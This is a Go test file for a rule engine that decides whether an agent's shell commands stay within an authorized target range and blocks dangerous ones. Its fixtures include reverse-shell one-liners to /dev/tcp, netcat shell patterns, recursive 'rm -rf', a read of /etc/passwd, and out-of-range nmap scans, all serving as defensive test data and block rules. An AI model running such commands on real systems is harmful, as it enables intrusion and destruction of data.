package scoperules

// The project command fence (4zdesign/20): command-like tool calls judge on a
// project rule section that names both the command's TARGETS and its CONTENT.
// One row is an object {id, action, target, content, desc}; target matches
// every address the command touches, content matches the raw command text;
// first hit wins, a miss falls to the section default. The tests pin the
// operator-visible contract: what a command may touch, what a command may do,
// and what the executor reads back when the fence refuses.

import (
	"encoding/json"
	"strings"
	"testing"
)

func commandSet(t *testing.T, raw string) *Set {
	t.Helper()
	set, err := Parse([]byte(raw))
	if err != nil {
		t.Fatalf("parse: %v", err)
	}
	return set
}

// The command section rides the same manifest document as the traffic table;
// a control plane (or node) without it must keep working byte for byte.
func TestParseCommandSection(t *testing.T) {
	if _, err := Parse([]byte(`{"enabled":true,"default_action":"record","rules":[],"command":{"enabled":true,"default_action":"review","rules":[{"id":"cf-1","action":"record","target":"10.0.128.0/18","content":"*"}]}}`)); err != nil {
		t.Fatalf("command section rejected: %v", err)
	}
	// A document without the section is the historical shape.
	if _, err := Parse([]byte(`{"enabled":true,"default_action":"record","rules":[]}`)); err != nil {
		t.Fatalf("plain table rejected: %v", err)
	}
	// Document-level problems still refuse the set.
	for name, doc := range map[string]string{
		"bad default": `{"enabled":true,"default_action":"record","rules":[],"command":{"enabled":true,"default_action":"allow","rules":[]}}`,
	} {
		if _, err := Parse([]byte(doc)); err == nil {
			t.Fatalf("%s: accepted an invalid command section", name)
		}
	}
	// Row-level problems drop the ROW with a warning; the rest judges
	// (红队 H33: one undecodable row used to cost the session its whole fence).
	set, err := Parse([]byte(`{"enabled":true,"default_action":"record","rules":[],"command":{"enabled":true,"default_action":"review","rules":[
		{"id":"cf-ok","action":"record","target":"*","content":"*"},
		{"id":"cf-bad-action","action":"deny","target":"*","content":"*"},
		{"id":"cf-bad-regex","action":"block","target":"*","content":"(unclosed"},
		{"id":"cf-bad-target","action":"record","target":"bad host/path","content":"*"},
		{"id":"cf-no-target","action":"record","content":"*"}]}}`))
	if err != nil {
		t.Fatalf("row-tolerant command parse: %v", err)
	}
	if len(set.Command.Rules) != 1 || set.Command.Rules[0].ID != "cf-ok" {
		t.Fatalf("command rows after tolerance = %+v", set.Command.Rules)
	}
	if len(set.Command.Warnings) != 4 {
		t.Fatalf("command warnings = %v", set.Command.Warnings)
	}
}

func TestCommandTargets(t *testing.T) {
	cases := []struct {
		name string
		cmd  string
		want []string
	}{
		{"plain ip", `nmap -sV 10.0.169.138 -p 80`, []string{"10.0.169.138"}},
		{"url hosts", `curl http://1.2.3.4/x http://a.example.com/y`, []string{"1.2.3.4", "a.example.com"}},
		{"user at host", `ssh admin@10.0.0.5`, []string{"10.0.0.5"}},
		{"dns server and domain", `dig @10.0.100.135 internal.example.com`, []string{"10.0.100.135", "internal.example.com"}},
		{"loopback exempt", `curl http://127.0.0.1:8080/x http://localhost/a`, nil},
		{"version not a target", `pip install opencv-python==4.10.0.84`, nil},
		{"script file not a target", `bash scan.sh && python3 run.py`, nil},
		{"cidr argument", `nmap -p- 10.0.0.0/8`, []string{"10.0.0.0/8"}},
		{"domain with port", `curl example.com:8080/x`, []string{"example.com"}},
		{"dedupe", `ping -c 2 1.2.3.4 1.2.3.4`, []string{"1.2.3.4"}},
		{"ipv6 literal", `curl 'http://[::1]:8080/'`, nil},
		{"quoted url", `curl "https://tsecbench.zc.tencent.com/openapi/v1/challenges"`, []string{"tsecbench.zc.tencent.com"}},
	}
	for _, tc := range cases {
		got := CommandTargets(tc.cmd)
		if len(got) != len(tc.want) {
			t.Fatalf("%s: targets = %v, want %v", tc.name, got, tc.want)
		}
		for i := range got {
			if got[i] != tc.want[i] {
				t.Fatalf("%s: targets = %v, want %v", tc.name, got, tc.want)
			}
		}
	}
}

const cmdSetJSON = `{
	"enabled": true, "default_action": "record", "rules": [],
	"command": {
		"enabled": true, "default_action": "review",
		"rules": [
			{"id": "cf-block", "action": "block", "target": "*", "content": "(?i)(bash\\s+-i\\b[^|]*>&\\s*/dev/(tcp|udp)/|\\bnc\\b[^|]*\\s-e\\s)", "desc": "反弹 shell"},
			{"id": "cf-cross", "action": "review", "target": "10.0.128.0/18", "content": "\\brm\\s+-[a-zA-Z]*r", "desc": "范围内禁递归删除"},
			{"id": "cf-range", "action": "record", "target": "10.0.128.0/18", "content": "*"}
		]
	}
}`

func TestJudgeCommand(t *testing.T) {
	set := commandSet(t, cmdSetJSON)
	cases := []struct {
		name   string
		cmd    string
		action string
		ruleID string
		missed bool
	}{
		{"in-range recon passes", `nmap -sV 10.0.169.138 -p 80`, "record", "cf-range", false},
		{"out-of-range target refuses under default", `nmap -sV 10.0.99.1`, "review", "", true},
		{"reverse shell refuses on content alone", `bash -i >& /dev/tcp/10.0.169.5/4444 0>&1`, "block", "cf-block", false},
		{"recursive delete in range holds", `rm -rf /opt/target/data`, "review", "cf-cross", false},
		{"mixed command refuses whole", `nmap 10.0.169.138 10.0.99.1`, "review", "", true},
		{"local command passes the object whitelist", `cat /etc/passwd | grep -i flag`, "record", "cf-range", false},
	}
	for _, tc := range cases {
		verdict, judged := set.JudgeCommand(tc.cmd)
		if !judged {
			t.Fatalf("%s: not judged", tc.name)
		}
		if verdict.Action != tc.action || verdict.RuleID != tc.ruleID || verdict.DefaultMissed != tc.missed {
			t.Fatalf("%s: verdict = %v (rule=%q missed=%v), want action=%s rule=%q missed=%v",
				tc.name, verdict.Action, verdict.RuleID, verdict.DefaultMissed, tc.action, tc.ruleID, tc.missed)
		}
	}
	// The refusal names the out-of-range targets so the control plane can queue
	// the asset with an address.
	verdict, _ := set.JudgeCommand(`nmap 10.0.169.138 10.0.99.1`)
	if !strings.Contains(verdict.Reason, "target=10.0.99.1") {
		t.Fatalf("refusal reason does not name the refused target: %q", verdict.Reason)
	}
	if !strings.Contains(verdict.Reason, "只覆盖直接写在命令里的地址") {
		t.Fatalf("refusal reason does not state the lexical boundary: %q", verdict.Reason)
	}
}

func TestJudgeCommandDisabled(t *testing.T) {
	set := commandSet(t, `{"enabled":true,"default_action":"record","rules":[],"command":{"enabled":false,"default_action":"review","rules":[]}}`)
	if _, judged := set.JudgeCommand(`nmap 10.0.99.1`); judged {
		t.Fatal("a disabled command section judged a command")
	}
	// The traffic table keeps its own switch: the traffic judge still judges.
	if _, judged := set.Judge("GET", "http://10.0.99.1/x"); !judged {
		t.Fatal("disabling the command section disabled the traffic table")
	}
}

// 红队回归（2026-11-29 探针）：each case is an attack or imprecision the
// probe found, pinned at the judge seam.
func TestRedTeamFixes(t *testing.T) {
	rows := []map[string]any{
		{"id": "cf-range", "action": "record", "target": "10.0.128.0/18", "content": "*"},
		{"id": "cf-block", "action": "block", "target": "*", "content": `(?i)bash\s+-i\b[^|;&]*>&\s*/dev/(tcp|udp)/`},
		{"id": "cf-rm", "action": "review", "target": "*", "content": `\brm\s+-[a-zA-Z]*[rRfF]`},
	}
	set, err := Parse([]byte(rtSetDoc(rows...)))
	if err != nil {
		t.Fatal(err)
	}
	t.Run("severity wins over row order", func(t *testing.T) {
		// The allow row is FIRST; the content rows still decide.
		v, _ := set.JudgeCommand("bash -i >& /dev/tcp/10.0.169.5/4444 0>&1")
		if v.Action != "block" || v.RuleID != "cf-block" {
			t.Fatalf("reverse shell = %v %v, want block/cf-block", v.Action, v.RuleID)
		}
		v, _ = set.JudgeCommand("rm -rf /tmp/x")
		if v.Action != "review" || v.RuleID != "cf-rm" {
			t.Fatalf("rm -rf = %v %v, want review/cf-rm", v.Action, v.RuleID)
		}
		v, _ = set.JudgeCommand("nmap -sV 10.0.169.138")
		if v.Action != "record" {
			t.Fatalf("in-range recon = %v, want record", v.Action)
		}
	})
	t.Run("the refusal names only out-of-range targets", func(t *testing.T) {
		v, _ := set.JudgeCommand("nmap 10.0.169.138 10.0.99.1")
		if strings.Contains(v.Reason, "10.0.169.138") {
			t.Fatalf("the in-range target was named as refused: %q", v.Reason)
		}
		if !strings.Contains(v.Reason, "target=10.0.99.1") {
			t.Fatalf("the out-of-range target is missing: %q", v.Reason)
		}
	})
	t.Run("a wider sweep than the row is not covered by it", func(t *testing.T) {
		v, _ := set.JudgeCommand("nmap -p80 10.0.128.0/17")
		if v.Action == "record" {
			t.Fatalf("a /17 sweep passed a /18 row: %+v", v)
		}
	})
	t.Run("extraction", func(t *testing.T) {
		cases := []struct {
			name, cmd, mustSee string
		}{
			{"tld generalization .internal", "nmap target.internal", "target.internal"},
			{"tld case-blind", "nmap EVIL.COM", "evil.com"},
			{"single-label after @", "ssh admin@intranet", "intranet"},
			{"bare ipv6", "nc -6 2001:db8::1 4444", "2001:db8::1"},
			{"hex integer", "nc 0x0a006301 80", "10.0.99.1"},
			{"leading-zero dotted (octal per inet_aton)", "nc 010.000.000.001 80", "8.0.0.1"},
			{"mixed hex dotted", "nc 0x0a.0.99.1 80", "10.0.99.1"},
			{"assignment is a target", "T=10.0.99.1; nmap $T", "10.0.99.1"},
			{"/dev/tcp is not a cidr", "bash -i >& /dev/tcp/10.0.99.9/4444 0>&1", "10.0.99.9"},
		}
		for _, c := range cases {
			got := CommandTargets(c.cmd)
			found := false
			for _, g := range got {
				if g == c.mustSee {
					found = true
				}
			}
			if !found {
				t.Errorf("%s: targets = %v, want %q", c.name, got, c.mustSee)
			}
		}
		// Innocent literals stay non-targets.
		for _, c := range []struct{ name, cmd, mustNotSee string }{
			{"double equals stays a version", "pip install pkg==1.2.3.4", "1.2.3.4"},
		} {
			for _, g := range CommandTargets(c.cmd) {
				if g == c.mustNotSee {
					t.Errorf("%s: %q extracted as a target", c.name, c.mustNotSee)
				}
			}
		}
	})
}

// rtSetDoc builds one manifest document whose command section carries rows
// in table order (mirrors the probe fixture that found the ordering defect).
func rtSetDoc(rows ...map[string]any) string {
	list := make([]any, 0, len(rows))
	for _, r := range rows {
		list = append(list, r)
	}
	doc := map[string]any{
		"enabled": true, "default_action": "record", "shadow": false, "rules": []any{},
		"command": map[string]any{"enabled": true, "default_action": "review", "rules": list},
	}
	b, _ := json.Marshal(doc)
	return string(b)
}
